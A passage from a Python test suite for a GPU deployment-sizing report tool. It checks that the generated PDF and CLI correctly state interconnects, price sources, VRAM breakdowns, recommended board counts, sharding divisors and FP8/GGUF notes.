                rows = [t for t in seen if t == "Single device" or t.startswith("Tensor parallel")]
                assert len(rows) == 1, (
                    f"{boards}x {card['name']}: expected one parallelism row, found {rows!r}")
                says_single = rows[0] == "Single device"
                asks_for_none = not any("parallel-size" in t for t in seen)
                assert says_single == asks_for_none, (
                    f"{boards}x {card['name']} ({gr.device_count_for(cfg)} devices) at {bpp} B/param: "
                    f"the row says {rows[0]!r} while the command "
                    f"{'asks for no parallelism' if asks_for_none else 'asks for it'}: "
                    + repr([t for t in seen if "parallel-size" in t]))
                if says_single:
                    single_dev += 1
                else:
                    multi_dev += 1
    # Or an iff that only ever saw one of its two sides would pass regardless.
    assert single_dev and multi_dev, (
        f"not discriminating: {single_dev} single-device and {multi_dev} multi-device "
        f"fitting configurations ({skipped} skipped)")

test("the parallelism row says single device exactly when the command asks for none",
     check_parallelism_row_agrees_with_the_command)


# ---- the interconnect, named on every form ---------------------------------
# Every value the catalog's `form` may take. The contract tests/model.test.js
# checks every row against; tests/parity.test.py carries the same four.
FORMS = ("sxm", "pcie", "consumer", "oam")


def check_every_pdf_surface_names_the_link_the_devices_use():
    """What the PDF prints, not what interconnect_name() returns: the title, the
    GPU configuration row and the notes each name the link, and on an OAM board
    none of them may say PCIe or NVLink under any wording — the downgrade note
    included. Every form, NVLink asked for and not, one domain and past it, with
    constants and without."""
    base = gr.GPUS["b200-192"]
    seen, checked = set(), 0
    for form in FORMS:
        for boards in (2, 16):
            for asked in (True, False):
                for perf_key in ("nvidia", "no-such-key"):
                    card = dict(base, form=form, perfKey=perf_key, name=f"probe {form} 192 GB")
                    with contextlib.redirect_stdout(io.StringIO()) as said:
                        nvlink = gr.nvlink_for(card, asked)
                    want = "NVLink" if nvlink else "Infinity Fabric" if form == "oam" else "PCIe"
                    cfg = dict(gr.arch_fields(gr.PRESETS["llama31-70b"]), bpp=2, ctx=8192, conc=16,
                               n_gpu=boards, gpu=card, nvlink=nvlink, kv_bpp=2, vendor=card["vendor"],
                               perfKey=perf_key, hf_model="m", model_name="M")
                    texts = story_strings(cfg)
                    label = (f"{form} x{boards}, NVLink {'asked for' if asked else 'not asked for'}, "
                             f"perfKey {perf_key}")
                    assert want in texts, f"{label}: no GPU configuration cell reads {want!r}"
                    assert any(f"({want})" in t for t in texts), f"{label}: the title does not name {want}"
                    # Notes are bulleted ("• …"), so the sentence is found, not anchored.
                    assert any(f"{want} interconnect assumed." in t for t in texts), (
                        f"{label}: the notes do not name {want}")
                    if form == "oam":
                        for other in ("PCIe", "NVLink"):
                            hit = [t for t in texts + [said.getvalue()] if other in t
                                   and not t.startswith("Note: ")]
                            assert not hit, f"{label}: an OAM board's PDF mentions {other}: {hit[0][:160]!r}"
                        if asked:
                            assert "using Infinity Fabric instead" in said.getvalue(), (
                                f"{label}: the downgrade note reads {said.getvalue()!r}")
                    else:
                        hit = [t for t in texts + [said.getvalue()] if "Infinity Fabric" in t]
                        assert not hit, f"{label}: a {form} board's PDF mentions Infinity Fabric: {hit[0][:160]!r}"
                    seen.add(want)
                    checked += 1
    assert seen == {"NVLink", "Infinity Fabric", "PCIe"}, f"the grid reached only {sorted(seen)}"
    assert checked == len(FORMS) * 2 * 2 * 2
    # And every real row, at several boards: the probes above are one-device
    # boards, so the MI250X — two devices a board — was never named above one
    # board, and a gate keyed on devices and count at once passed (cold check,
    # round 1). NVLink as every builder grants it.
    rows = 0
    for slug, row in gr.GPUS.items():
        for boards in (2, 3, 16):
            for asked in (True, False):
                nvlink = gr.supports_nvlink(row) and asked
                want = "NVLink" if nvlink else "Infinity Fabric" if row["form"] == "oam" else "PCIe"
                cfg = dict(gr.arch_fields(gr.PRESETS["llama31-70b"]), bpp=2, ctx=8192, conc=16,
                           n_gpu=boards, gpu=row, nvlink=nvlink, kv_bpp=2, vendor=row["vendor"],
                           perfKey=row["perfKey"], hf_model="m", model_name="M")
                texts = story_strings(cfg)
                label = f"{slug} x{boards}, NVLink {'asked for' if asked else 'not asked for'}"
                assert want in texts, f"{label}: no GPU configuration cell reads {want!r}"
                assert any(f"({want})" in t for t in texts), f"{label}: the title does not name {want}"
                assert any(f"{want} interconnect assumed." in t for t in texts), f"{label}: the notes do not name {want}"
                rows += 1
    assert any(r["form"] == "oam" and r["devices"] > 1 for r in gr.GPUS.values()), (
        "no real row is a multi-device OAM board, so the case that failed is not in the grid")
    assert rows == len(gr.GPUS) * 3 * 2


test("every PDF surface names the link the devices actually talk over, on every form",
     check_every_pdf_surface_names_the_link_the_devices_use)


def check_interactive_names_an_oam_boards_fabric():
    """The interactive CLI skips the NVLink question on a board without it and
    says what it assumes instead — which, on an OAM board, is its fabric."""
    card = dict(gr.GPUS["b200-192"], form="oam", name="probe oam 192 GB")
    buf = io.StringIO()
    with unittest.mock.patch.dict(gr.GPUS, {"probe-oam": card}):
        answers = [str(list(gr.PRESETS).index("llama31-8b") + 1),
                   str(list(gr.GPUS).index("probe-oam") + 1), "2",
                   "3", "n", str(REQ["ctx"]), str(REQ["conc"])]
        with unittest.mock.patch("builtins.input", side_effect=answers), contextlib.redirect_stdout(buf):
            cfg = gr.interactive_mode()
    out = buf.getvalue()
    assert cfg["nvlink"] is False, f"an OAM board came out of the CLI with nvlink={cfg['nvlink']!r}"
    assert "probe oam 192 GB has no NVLink — its devices use Infinity Fabric." in out, out[-400:]
    assert "assuming PCIe" not in out, "the CLI told an OAM board's reader it would assume PCIe"


test("the interactive CLI names an OAM board's fabric when it skips the NVLink question",
     check_interactive_names_an_oam_boards_fabric)


# ---- a price tier with no confirmed price ---------------------------------
NO_PRICE = "no confirmed hourly price"
TIER_ROWS = (("hyper", "Hyperscaler", "hourly_hyper"), ("spec", "Specialized", "hourly_spec"),
             ("spot", "Spot / marketplace", "hourly_spot"))


def check_a_null_tier_stays_none_and_every_pdf_surface_says_so():
    """A tier the catalog records as null has no confirmed hourly price. compute()
    keeps it None, the cost table prints a dash in each figure's place, the
    Source line says why, and nothing in the report reads "None", "nan" or
    "$0.00" — nor a neighbouring tier's price in the empty row. Every non-empty
    set of null tiers, one board and three. The card carries h100-80's
    provenance, so a source attached to a null tier would show."""
    base = gr.GPUS["h100-80"]
    checked = 0
    for mask in range(1, 8):
        for boards in (1, 3):
            card = dict(base)
            nulls = [t for i, (t, _, _) in enumerate(TIER_ROWS) if mask & (1 << i)]
            for t in nulls:
                card[t] = None
            label = f"null {'+'.join(nulls)}, {boards} board{'s' if boards > 1 else ''}"
            cfg = dict(gr.arch_fields(gr.PRESETS["llama31-8b"]), bpp=2, ctx=8192, conc=16,
                       n_gpu=boards, gpu=card, nvlink=True, kv_bpp=2, vendor=card["vendor"],
                       perfKey=card["perfKey"], hf_model="m", model_name="M")
            c = gr.compute(cfg)
            texts = story_strings(cfg)
            for tier, row_label, field in TIER_ROWS:
                at = texts.index(row_label)
                cells = texts[at + 1:at + 4]
                if tier in nulls:
                    assert c[field] is None, f"{label}: compute() {field} is {c[field]!r}, not None"
                    assert cells == ["—", "—", "—"], f"{label}: the {row_label} row reads {cells}"
                else:
                    assert c[field] == card[tier] * boards, f"{label}: {field}"
                    assert cells[0] == f"${card[tier]:.2f}" and cells[1] == f"${card[tier] * boards:.2f}", (
                        f"{label}: the {row_label} row reads {cells}")
            source = next(t for t in texts if t.startswith("Source — "))
            for tier, row_label, _ in TIER_ROWS:
                name = {"hyper": "Hyperscaler", "spec": "Specialized", "spot": "Spot"}[tier]
                if tier in nulls:
                    assert f"{name}: {NO_PRICE}." in source, f"{label}: the Source line reads {source!r}"
            for bad in ("None", "nan", "$0.00", "$0 "):
                hit = [t for t in texts if bad in t]
                assert not hit, f"{label}: the report prints {bad!r}: {hit[0][:160]!r}"
            if "hyper" in nulls:
                assert not any(base["priceSource"]["hyper"]["sku"] in t for t in texts), (
                    f"{label}: a null hyper tier still names its source")
            assert any('"No confirmed hourly price" marks a tier' in t for t in texts), (
                f"{label}: the notes do not explain the wording a null tier shows")
            checked += 1
    assert checked == 7 * 2
    priced = story_strings(dict(gr.arch_fields(gr.PRESETS["llama31-8b"]), bpp=2, ctx=8192, conc=16,
                                n_gpu=1, gpu=base, nvlink=True, kv_bpp=2, vendor=base["vendor"],
                                perfKey=base["perfKey"], hf_model="m", model_name="M"))
    assert not any("No confirmed hourly price" in t for t in priced), (
        "a card with every tier priced explains a wording it never shows")


test("a price tier with no confirmed price stays None, and every PDF surface says so",
     check_a_null_tier_stays_none_and_every_pdf_surface_says_so)


def check_the_cli_menu_prints_only_the_prices_a_card_has():
    """The interactive GPU menu shows each card's spot-to-hyperscaler span. A card
    with a null tier shows the tiers it does price, cheapest tier first, and a
    card with none says so — never "$None". Cards priced on both ends keep the
    line they always had."""
    base = gr.GPUS["h100-80"]
    shapes = {"probe-none": (None, None, None), "probe-spec": (None, 3.8, None),
              "probe-no-hyper": (None, 2.39, 1.11), "probe-all": (6.0, 2.39, 1.11)}
    extra = {k: dict(base, hyper=h, spec=sp, spot=st, priceSource={}, name=f"{k} 80 GB")
             for k, (h, sp, st) in shapes.items()}
    buf = io.StringIO()
    with unittest.mock.patch.dict(gr.GPUS, extra):
        answers = [str(list(gr.PRESETS).index("llama31-8b") + 1), str(list(gr.GPUS).index("h100-80") + 1),
                   "1", "3", "n", str(REQ["ctx"]), str(REQ["conc"])]
        with unittest.mock.patch("builtins.input", side_effect=answers), contextlib.redirect_stdout(buf):
            gr.interactive_mode()
    menu = {line.split(".", 1)[1].split()[0]: line for line in buf.getvalue().splitlines()
            if re.match(r"^\s+\d+\. ", line)}
    want = {"probe-none": f"({base['bw']} GB/s, {NO_PRICE})", "probe-spec": f"({base['bw']} GB/s, $3.8/hr)",
            "probe-no-hyper": f"({base['bw']} GB/s, $1.11-$2.39/hr)", "probe-all": f"({base['bw']} GB/s, $1.11-$6.0/hr)"}
    for k, tail in want.items():
        assert menu[k].endswith(tail), f"{k}: the menu line reads {menu[k]!r}, expected it to end {tail!r}"
    assert not any("None" in line for line in menu.values()), "the menu printed None"


test("the CLI menu prints only the prices a card has", check_the_cli_menu_prints_only_the_prices_a_card_has)


# ---- the VRAM breakdown row adds up ---------------------------------------
# A reader adds a breakdown up. Before the weights divisor was corrected this
# row did add up, because nothing replicated; correcting it broke the relation
# and left a 263 GiB gap with no caption on a 12-device 70B. Pinned on the
# rendered cells rather than the arithmetic behind them, which is a tautology.
# The tolerance is the formatter's own: fmt_gb rounds to the integer above 100,
# one decimal above 10 and two below, so each cell carries at most half of its
# last digit.
print("\nThe VRAM breakdown row adds up to the total printed beside it")


def check_vram_breakdown_row_sums():
    import re

    def grain(v):
        return 0.5 if v >= 100 else 0.05 if v >= 10 else 0.005

    with_copies = single_copy = 0
    for preset, boards, card in (("llama31-70b", 12, dict(DUAL, devices=1, gb=80, name="S")),
                                 ("llama31-70b", 1, dict(DUAL, devices=1, gb=80, name="S")),
                                 ("llama31-70b", 4, DUAL),
                                 ("llama31-70b", 64, dict(DUAL, devices=1, gb=80, name="S")),
                                 ("dsv3-671b", 16, dict(DUAL, devices=1, gb=80, name="S")),
                                 ("qwen3-30b", 12, dict(DUAL, devices=1, gb=80, name="S"))):
        cfg = dict(gr.arch_fields(gr.PRESETS[preset]), bpp=2, ctx=8192, conc=16,
                   n_gpu=boards, gpu=card, nvlink=True, kv_bpp=2, vendor=card["vendor"],
                   perfKey=card["perfKey"], hf_model="m", model_name="M")
        comp = gr.compute(dict(cfg))
        blob = report_text(card, boards, preset=preset, bpp=2)
        # A metric cell is one Paragraph carrying its own label and value:
        #   <font ...>Weights (3 copies)</font><br/><font ...><b>391 GiB</b></font>
        # Parsed as pairs so this reads the cells the reader sees, not the
        # arithmetic behind them, which would be a tautology.
        cells = dict(re.findall(
            r"<font[^>]*>([^<]+)</font><br/><font[^>]*><b>([^<]+)</b></font>", "\n".join(blob)))
        label = "Weights" if comp["model_copies"] <= 1 else f"Weights ({comp['model_copies']:g} copies)"
        total_label = "Total" if comp["model_copies"] <= 1 else "Total (cluster)"
        assert label in cells, f"{preset} at {boards}: no {label!r} cell in the report: {sorted(cells)}"
        if comp["model_copies"] > 1:
            with_copies += 1
        else:
            single_copy += 1
        vals = []
        for want in (label, "KV cache", "Act + OH", total_label):
            assert want in cells, f"{preset} at {boards}: no {want!r} cell: {sorted(cells)}"
            vals.append(float(re.sub(r"[^0-9.]", "", cells[want])))
        tol = sum(grain(v) for v in vals)
        assert abs(vals[0] + vals[1] + vals[2] - vals[3]) <= tol, (
            f"{preset} at {boards} boards ({comp['model_copies']:g} copies): "
            f"{vals[0]} + {vals[1]} + {vals[2]} = {sum(vals[:3])}, but the row prints {vals[3]}")
    assert with_copies and single_copy, (
        f"only reached one regime: {with_copies} replicated, {single_copy} single-copy")

test("the report's VRAM breakdown row sums to its own total",
     check_vram_breakdown_row_sums)


# ---- the board count page 1 recommends -----------------------------------
# It used to be ceil(total_gb / (0.9 * device_gb)): a cluster total divided by
# one device's capacity, which is circular because buying boards changes the
# split. It did not merely round badly, it diverged — 70B AWQ over nine RTX
# 4090s printed "Need 15+ boards" and re-asking at fifteen printed 25, then 42;
# 123B bf16 over T4s printed a number where no board count ever fits. So the
# property is stated as something a reader can act on, without reference to any
# formula: whatever number the report prints, recomputing the configuration at
# that number must fit, and where nothing fits it must say so instead.
print("\nThe board count the report recommends is one this engine agrees with")


def check_recommended_board_count_actually_fits():
    import re
    recommended = impossible = 0
    for preset, bpp, card, boards in (("llama31-70b", 0.5, dict(DUAL, devices=1, gb=24, name="S"), 9),
                                      ("mistral-lg-123b", 2, dict(DUAL, devices=1, gb=16, name="S"), 24),
                                      ("llama31-70b", 2, dict(DUAL, devices=1, gb=80, name="S"), 1),
                                      ("llama31-70b", 2, DUAL, 1),
                                      ("dsv3-671b", 1, DUAL, 2)):
        cfg = dict(gr.arch_fields(gr.PRESETS[preset]), ctx=8192, conc=16, n_gpu=boards,
                   gpu=card, nvlink=True, kv_bpp=2, bpp=bpp, vendor=card["vendor"],
                   perfKey=card["perfKey"], hf_model="m", model_name="M")
        comp = gr.compute(dict(cfg))
        if comp["fits"]:
            continue
        blob = "\n".join(report_text(card, boards, preset=preset, bpp=bpp))
        named = re.search(r"Smallest fit: (\d+) boards", blob)
        want, capped = gr.boards_needed(cfg, comp)
        if want is None:
            impossible += 1
            assert not named, f"nothing fits, but the report still names {named.group(1)} boards"
            assert not re.search(r"\d+\+ boards", blob), (
                "nothing fits, but the report claims a count and everything above it")
            assert "No number of these boards fits" in blob, (
                f"the report must say plainly that nothing fits:\n{blob[:400]}")
            assert capped is False, "a capped search must not be reported as impossible"
            continue
        recommended += 1
        assert named and int(named.group(1)) == want, (
            f"{preset}: report names {named and named.group(1)} boards, the search says {want}")
        # The claim: recompute the whole configuration there and ask the engine.
        at = gr.compute(dict(cfg, n_gpu=want))
        assert at["fits"], (
            f"{preset}: the report recommends {want} boards, which recomputes to "
            f"{at['per_total']} GiB per device against {at['device_gb']} "
            f"(TP={at['tp']} x DP={at['dp']})")
        # Smallest, not merely sufficient.
        for n in range(1, want):
            assert not gr.compute(dict(cfg, n_gpu=n))["fits"], (
                f"{preset}: {want} boards recommended but {n} already fits")
    assert recommended and impossible, (
        f"did not reach both outcomes: {recommended} recommended, {impossible} impossible")

test("recomputing at the recommended board count fits, or the report says none does",
     check_recommended_board_count_actually_fits)


# ---- the prose about the divisor, against the divisor ---------------------
# A number going wrong is caught by the pins in parity.test.py. A *sentence*
# going wrong is not: "Per-device VRAM above assumes weights sharded across all
# 12 devices" was a statement about the arithmetic, and the commit that started
# dividing by tp turned it false while every numeric assertion in this suite
# still passed. That is why this exists and why it went red on that commit
# rather than after it. This is the report README.md calls procurement-ready,
# and a document that misdescribes its own divisor is a worse failure than one
# that prints a wrong number, because the wrong number at least looks like one.
print("\nEvery sentence about the divisor states the divisor that was used")


def check_divisor_prose_matches_the_arithmetic():
    import re
    # Four kinds of claim, and conflating them hides exactly what the sentences
    # exist to disclose:
    #   divisor      what the per-device weights figure was divided by — tp for
    #                a dense model, the device count for an MoE.
    #   tp           what the emitted command shards by.
    #   dp           how many copies of the model the cluster holds.
    #   device_count what the KV cache was divided by, which is every device
    #                whatever the model does, because DP partitions requests.
    claims = [
        ("dense divisor claim",
         re.compile(r"weights and activations above are divided by (\d+), the sharding"), "tp"),
        ("dense KV claim",
         re.compile(r"KV cache is divided by all (\d+) devices"), "device_count"),
        ("dense replica claim",
         re.compile(r"full copy of the model in each of the (\d+) data-parallel"), "dp"),
        ("moe divisor claim",
         re.compile(r"Per-device weights above is divided by all (\d+) devices"), "divisor"),
        ("moe aside on attention", re.compile(r"shard only (\d+) ways"), "tp"),
        ("moe aside on the dense rule",
         re.compile(r"Dense models in this report divide by (\d+)"), "tp"),
        ("split claim", re.compile(r"TP=(\d+) x DP=(\d+) is a starting point"), ("tp", "dp")),
    ]
    seen = {name: 0 for name, _, _ in claims}
    for card, counts in ((dict(DUAL, devices=1, gb=80, name="S"),
                          (10, 12, 16, 20, 24, 40, 100, 128)),
                         # Boards that are two devices each: the sentence counts
                         # devices, and a board count that happened to be the
                         # divisor would hide the difference.
                         (DUAL, (5, 6, 8, 12))):
        for boards in counts:
            # Both regimes. A dense-only sweep leaves every MoE sentence unread,
            # and the MoE sentences are the ones describing a divisor this
            # engine deliberately did not correct.
            for active in (100, 5):
                cfg, text = report_strings(card, boards, bpp=0.5, active=active)
                comp = gr.compute(cfg)
                # Read back out of the result rather than assumed to be the
                # device count or tp: if the engine changes what it divides by,
                # this moves with it, and the test keeps comparing the prose
                # against the arithmetic instead of against an assumption of
                # its own.
                divisor = comp["weights_gb"] / comp["per_w"]
                targets = {"divisor": divisor, "tp": comp["tp"], "dp": comp["dp"],
                           "device_count": comp["device_count"]}
                blob = "\n".join(text)
                for name, rx, against in claims:
                    names = against if isinstance(against, tuple) else (against,)
                    for m in rx.finditer(blob):
                        seen[name] += 1
                        for claimed, key in zip(m.groups(), names):
                            want = targets[key]
                            assert abs(int(claimed) - want) <= abs(want) * 1e-9, (
                                f"{boards} boards x {card['devices']} devices, "
                                f"{'MoE' if comp['is_moe'] else 'dense'} "
                                f"(TP={comp['tp']} x DP={comp['dp']}): the {name} says "
                                f"{claimed}, but {key} is {want} — {m.group(0)!r}")
    # A regex that matches nothing asserts nothing, and rewording the note is
    # exactly how this test would stop looking with no one the wiser.
    silent = [n for n, k in seen.items() if not k]
    assert not silent, f"never found in any generated report: {silent}"

test("the note's divisor is the divisor the per-device figure was computed with",
     check_divisor_prose_matches_the_arithmetic)


# ---- tp/dp in a config are inert, and that is load-bearing ----------------
print("\ntp and dp in a JSON config are carried through and ignored")


def check_tp_dp_json_keys_are_inert():
    """compute() derives the split and reads nothing from cfg.

    from_json() copies through every key it does not recognise — the
    default-allow property this file pins elsewhere — and neither REQUEST_KEYS
    nor ARCH_TYPES mentions tp or dp, so validate_arch() never sees them. An
    earlier version of the split refactor read them here, and two previously
    inert keys became live and unvalidated: {"n_gpu": 1, "dp": 3} emitted
    --data-parallel-size 3 beside a "Single device" row, and {"tp": "4"} raised
    a TypeError out of `tp * dp`. Nothing but a comment defends that today, and
    a comment is not a test — the next person reasoning about where a TP/DP
    control would plug in will find exactly the same seam.
    """
    base = {"preset": "llama31-8b", "gpu": "h100-80", "n_gpu": 12,
            "bpp": 1, "ctx": 8192, "conc": 8}
    # The other from_json branch: no preset, cfg built straight from the user's
    # own keys, which is where an unknown key is copied through most directly.
    raw = {"params": 8, "layers": 32, "kv_heads": 8, "h_dim": 128, "gpu": "h100-80",
           "n_gpu": 9, "bpp": 1, "ctx": 8192, "conc": 8, "hf_model": "acme/raw-8b"}
    poisons = [{"tp": 1}, {"dp": 1}, {"tp": 16, "dp": 4}, {"tp": "4"},
               {"tp": 2.0}, {"tp": 0}, {"dp": -1}, {"tp": None}]
    for branch, spec in (("preset", base), ("raw", raw)):
        path = write_json(spec)
        try:
            clean_cfg = gr.from_json(path)
            clean = gr.compute(clean_cfg)
            clean_cmd = gr.build_vllm_cmd(clean_cfg, clean)
        finally:
            os.unlink(path)
        for poison in poisons:
            path = write_json(dict(spec, **poison))
            try:
                cfg = gr.from_json(path)
            finally:
                os.unlink(path)
            # The keys must actually arrive and be ignored. If from_json ever
            # started filtering them out this would pass for the wrong reason,
            # and the seam it is guarding would be open again the moment the
            # filter moved.
            missing = [k for k in poison if k not in cfg]
            assert not missing, (
                f"{branch} branch: {missing} never reached cfg, so this proves nothing "
                "about compute() ignoring them")
            got = gr.compute(cfg)
            drift = [f"{k}: {clean.get(k)!r} -> {got.get(k)!r}"
                     for k in set(clean) | set(got) if clean.get(k) != got.get(k)]
            assert not drift, (
                f"{branch} branch: {poison} changed compute()'s answer — "
                + "; ".join(drift[:4]))
            cmd = gr.build_vllm_cmd(cfg, got)
            assert cmd == clean_cmd, (
                f"{branch} branch: {poison} changed the emitted command:\n{cmd}")

def check_fp8_note_rides_the_pdf():
    """The PDF is the surface that gets forwarded to someone who did not pick
    the hardware, and its FP8 note had no coverage at all — deleting it was
    fully green, assets included. Two-sided: the note must be absent on silicon
    that does have FP8 tensor cores, or it is noise on the common case."""
    NOTE = "no FP8 tensor cores"
    for slug, has_fp8 in (("a100-80", False), ("t4-16", False),
                          ("h100-80", True), ("b200-192", True)):
        card = dict(gr.GPUS[slug])
        # bpp=1 with the quant string, the way the UI emits FP8.
        cfg, text = report_strings(card, 1, bpp=1, quant="fp8")
        blob = "\n".join(text)
        comp = gr.compute(cfg)
        assert comp["fp8_no_tensor_cores"] is (not has_fp8), (
            f"{slug}: caps.fp8 is {has_fp8} but compute() says "
            f"fp8_no_tensor_cores={comp['fp8_no_tensor_cores']}")
        if has_fp8:
            assert NOTE not in blob, (
                f"{slug} has FP8 tensor cores, but the report says it does not")
        else:
            assert NOTE in blob, (
                f"{slug} has no FP8 tensor cores and the report never says so. "
                f"The compute ceiling and TTFT it prints are the FP16 ones.")
            # And the note must name the card, not gesture at it — a reader of a
            # forwarded PDF did not choose the hardware and may not know which it is.
            assert card["name"].replace(" GB", "GB") in blob or card["name"] in blob, (
                f"{slug}: the FP8 note does not name the card it is about")

test("the PDF says when FP8 was asked for on silicon that cannot run it",
     check_fp8_note_rides_the_pdf)


# The sentences are a contract, so they are literals here rather than read back
# from gr.GGUF_GUIDANCE: an expectation taken from the engine follows any edit to it.
GGUF_LINES = [
    ("GGUF support left vLLM's core in v0.24.0 and moved to a separate plugin.",
     "https://github.com/vllm-project/vllm/releases/tag/v0.24.0"),
    ("Install `vllm-gguf-plugin` before serving a GGUF model. Point the command at a GGUF "
     "checkpoint, either a Hugging Face repo as `repo_id:quant_type` (for example "
     "`unsloth/Qwen3-0.6B-GGUF:Q4_K_M`) or a local `.gguf` file, and pass the base model's "
     "tokenizer with `--tokenizer`.",
     "https://docs.vllm.ai/en/v0.30.0/features/quantization/gguf.html"),
    ('vLLM calls its GGUF support "highly experimental and under-optimized".',
     "https://docs.vllm.ai/en/v0.30.0/features/quantization/gguf.html"),
    ("For GGUF specifically, llama.cpp or Ollama is the better-supported path; AWQ or GPTQ "
     "is the usual choice on vLLM.",
     None),
]


def prec_quant_pairs():
    """Every --prec value from_cli_args() knows, with the quantization it maps to:
    its PRECISIONS table, so a precision added there is covered here too. What the
    table says is pinned separately, against PRECISIONS_CONTRACT: expectations read
    from the table follow any change made to it."""
    pairs = [(token, quant) for token, (bpp, quant) in gr.PRECISIONS.items()]
    assert {q for _, q in pairs} >= {"", "fp8", "awq", "gptq", "gguf"}, pairs
    return pairs


def check_gguf_guidance_rides_the_pdf():
    for token, quant in prec_quant_pairs():
        args = cli_args_for("llama31-8b")
        args.prec = token
        cfg = gr.from_cli_args(args)
        assert gr.compute(cfg)["fits"], f"--prec {token}: 8B should fit one H100, or this checks nothing"
        blob = "\n".join(story_strings(cfg))
        gguf = quant == "gguf"
        for line, source in GGUF_LINES:
            want = line.replace("`", "") + (f" (source: {source})" if source else "")
            assert (want in blob) == gguf, (
                f"--prec {token}: the PDF {'lacks' if gguf else 'shows'} {want!r}")
        assert not re.search(r"not a repo|single \.?gguf file", blob, re.I), (
            f"--prec {token}: the retired single-file claim is back")
    # And no command, no guidance: a plan that does not fit prints none.
    args = cli_args_for("llama31-70b")
    args.prec, args.gpu = "q4km", "t4-16"
    cfg = gr.from_cli_args(args)
    assert not gr.compute(cfg)["fits"], "70B at Q4_K_M should not fit one T4, or this checks nothing"
    blob = "\n".join(story_strings(cfg))
    for line, _ in GGUF_LINES:
        assert line.replace("`", "") not in blob, f"guidance for a command the PDF does not print: {line!r}"

test("every GGUF level's PDF names the plugin with its sources, and nothing else does",
     check_gguf_guidance_rides_the_pdf)


test("tp and dp in a JSON config reach cfg and change nothing",
     check_tp_dp_json_keys_are_inert)


# ---- cost provenance: a named source, or "not recorded" said plainly --------
print("\nCost provenance: a named source, or \"not recorded\" said plainly, never a guess")

OLD_COMPOSITES = ("AWS/GCP/Azure", "Lambda/CoreWeave", "Vast.ai)",
                  "AWS, GCP, Azure on-demand", "Lambda, CoreWeave, RunPod", "Vast.ai, spot instances")
PROVIDER_NAMES_LIST = ("Azure", "AWS", "Lambda", "CoreWeave", "Vast.ai")
# General, not exact: two or more provider-ish names joined by a comma or
# slash, wherever they occur — mirrors tests/model.test.js's MULTI_PROVIDER,
# added after a cold-check sabotage appended " (AWS, GCP, Azure)" after an
# otherwise-correct JS label and none of the three exact phrases above
# matched a shorter list in a different shape. A real sourced label never
# joins two provider names this way.
MULTI_PROVIDER = re.compile(
    r"\b(?:AWS|GCP|Azure|Lambda|CoreWeave|RunPod|Vast\.ai)(?:\s*[,/]\s*"
    r"(?:AWS|GCP|Azure|Lambda|CoreWeave|RunPod|Vast\.ai)){1,}")


def check_price_source_label_format_is_a_fixed_expectation():
    """The discovery sweeps below compute their own "expected" string by
    calling gr.price_source_label(), which proves the PDF agrees with that
    function but cannot catch a bug inside the function itself — a version
    that quietly dropped the date would still match its own output. This is
    the check that cannot pass that way: every expected string is a literal,
    typed once, independent of the function under test."""
    gpu = {"priceSource": {"hyper": {"provider": "azure", "sku": "Standard_ND96isr_H100_v5",
                                      "region": "eastus", "date": "2026-09-16"}}}
    assert gr.price_source_label(gpu, "hyper") == (
        "Azure · Standard_ND96isr_H100_v5 · eastus · read 2026-09-16")

    for provider_id, name in (("azure", "Azure"), ("aws", "AWS"), ("lambda", "Lambda"),
                              ("coreweave", "CoreWeave"), ("vast", "Vast.ai")):
        g = {"priceSource": {"spot": {"provider": provider_id, "sku": "X",
                                       "region": "global", "date": "2026-01-01"}}}
        assert gr.price_source_label(g, "spot") == f"{name} · X · global · read 2026-01-01", (
            f"provider id {provider_id!r} did not render as {name!r}")

    # An unrecognised provider id falls back to itself instead of raising or
    # silently dropping the field.
    unknown = {"priceSource": {"spec": {"provider": "newvendor", "sku": "Y", "region": "r", "date": "d"}}}
    assert gr.price_source_label(unknown, "spec") == "newvendor · Y · r · read d"

    assert gr.price_source_label({}, "hyper") == "not recorded"
    assert gr.price_source_label({"priceSource": {}}, "hyper") == "not recorded"
    leaky = {"priceSource": {"spec": {"provider": "x", "sku": "y", "region": "z", "date": "d"}}}
    assert gr.price_source_label(leaky, "hyper") == "not recorded", (
        "a sourced spec tier must not leak into a hyper lookup")

    # A price read by hand off the provider's page: named and dated, and saying so.
    hand = {"provider": "RunPod", "sku": "MI300X (Secure Cloud)", "region": "global",
            "date": "2026-09-23", "price": 2.39, "url": "https://www.runpod.io/gpu-models/mi300x"}
    assert gr.price_source_label({"spec": 2.39, "priceRecord": {"spec": hand}}, "spec") == (
        "RunPod · MI300X (Secure Cloud) · global · recorded by hand 2026-09-23, not re-checked weekly")
    assert gr.price_source_label({"spec": 2.39, "priceRecord": {"spot": hand}}, "spec") == "not recorded", (
        "a hand record on another tier leaked into this one")
    assert gr.price_source_label(dict(gpu, priceRecord={"hyper": hand}), "hyper") == (
        "Azure · Standard_ND96isr_H100_v5 · eastus · read 2026-09-16"), "a hand record displaced a reading"
    assert gr.price_source_label({"spot": None, "priceRecord": {"spot": hand}}, "spot") == (
        "no confirmed hourly price"), "a null tier rendered the hand record attached to it"
    # Looked up by the tier asked about: a lookup hard-wired to "spec" passed
    # while every real record sat on spec (cold check, round 1).
    for on in ("hyper", "spec", "spot"):
        for asked in ("hyper", "spec", "spot"):
            got = gr.price_source_label({"hyper": 1, "spec": 1, "spot": 1, "priceRecord": {on: hand}}, asked)
            want = ("RunPod · MI300X (Secure Cloud) · global · recorded by hand 2026-09-23, not re-checked weekly"
                    if asked == on else "not recorded")
            assert got == want, f"a record on {on}, asked about {asked}: {got!r}"

test("price_source_label formats provider, SKU, region and date — a fixed expectation",
     check_price_source_label_format_is_a_fixed_expectation)


# On a card with a null tier, the one sentence that explains the table's wording for it.
NULL_TIER_SENTENCE = ("\"No confirmed hourly price\" marks a tier for which no provider's own page "
                      "prices this card by the hour.")
# On a card with a lead, the one sentence that says what a lead is.
LEAD_SENTENCE = ("A lead is an hourly price found but not confirmed: it is shown with why, and no figure in "
                 "this report uses it.")
NOTES_PRICE_SENTENCE = (
    "GPU prices are mid-2026 per-board/hr figures across 3 tiers: hyperscaler, "
    "specialized, spot/marketplace — see each tier's own source above, or "
    '"not recorded" where it has no confirmed source.')


def catalog_note_text(gpu, tier):
    """The catalog's own note for a tier, in the one form both engines print it:
    the reason as written, then "Checked <date>." Only where the tier has neither
    an automated reading nor a hand record. Written out here rather than taken
    from generate_report.py: this is the contract the PDF is held to."""
    note = (gpu.get("priceNote") or {}).get(tier)
    other = (gpu.get("priceSource") or {}).get(tier) or (gpu.get("priceRecord") or {}).get(tier)
    return f"{note['reason']} Checked {note['checked']}." if note and not other else ""


def check_pdf_cost_section_names_a_source_or_says_not_recorded():
    """Mirrors tests/model.test.js's discovery sweep for the same requirement,
